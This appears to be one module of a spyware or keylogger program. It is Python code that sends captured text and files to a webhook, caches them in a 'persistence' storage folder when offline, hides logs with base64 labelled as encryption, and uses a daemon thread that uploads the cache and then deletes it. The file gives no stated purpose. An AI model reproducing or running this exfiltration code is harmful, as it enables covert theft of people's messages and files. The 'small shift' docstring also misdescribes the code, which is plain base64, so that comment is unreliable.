import requests
import os
import time
import base64
import threading
from config import WEBHOOK_URL, SYNC_INTERVAL
from persistence import get_storage_path

def encrypt(data):
    """Simple 'cute' encryption using base64 and a small shift."""
    encoded = base64.b64encode(data.encode()).decode()
    return encoded

def decrypt(data):
    """Decrypts the simple base64 encoded data."""
    decoded = base64.b64decode(data.encode()).decode()
    return decoded

def is_online():
    """Checks if there is an active internet connection."""
    try:
        requests.get("https://www.google.com", timeout=5)
        return True
    except:
        return False

def send_message(message):
    """Sends a message or saves it locally if offline."""
    if is_online():
        try:
            data = {"content": message}
            requests.post(WEBHOOK_URL, json=data)
            return
        except:
            pass
    
    # Save locally if offline or request failed
    storage_path = get_storage_path()
    log_file = os.path.join(storage_path, f"log_{int(time.time())}.txt")
    with open(log_file, "w") as f:
        f.write(encrypt(message))

def send_file(file_path, description="File attachment"):
    """Sends a file or moves it to storage if offline."""
    if is_online():
        try:
            with open(file_path, "rb") as f:
                files = {"file": (os.path.basename(file_path), f)}
                data = {"content": description}
                response = requests.post(WEBHOOK_URL, data=data, files=files)
                if response.status_code == 200:
                    return
        except:
            pass
            
    # Save locally if offline or request failed
    storage_path = get_storage_path()
    new_path = os.path.join(storage_path, os.path.basename(file_path))
    try:
        if os.path.exists(file_path):
            os.rename(file_path, new_path)
    except:
        pass

def sync_thread():
    """Background thread that periodically uploads cached files."""
    while True:
        time.sleep(SYNC_INTERVAL)
        if is_online():
            storage_path = get_storage_path()
            for filename in os.listdir(storage_path):
                file_full_path = os.path.join(storage_path, filename)
                try:
                    if filename.startswith("log_"):
                        # Handle encrypted text logs
                        with open(file_full_path, "r") as f:
                            content = decrypt(f.read())
                        requests.post(WEBHOOK_URL, json={"content": f"**[Offline Log Synced]**\n{content}"})
                    else:
                        # Handle images/files
                        with open(file_full_path, "rb") as f:
                            files = {"file": (filename, f)}
                            requests.post(WEBHOOK_URL, data={"content": "**[Offline File Synced]**"}, files=files)
                    
                    os.remove(file_full_path) # Delete after successful sync
                except Exception as e:
                    print(f"[-] Sync failed for {filename}: {e}")

def start_syncer():
    thread = threading.Thread(target=sync_thread, daemon=True)
    thread.start()
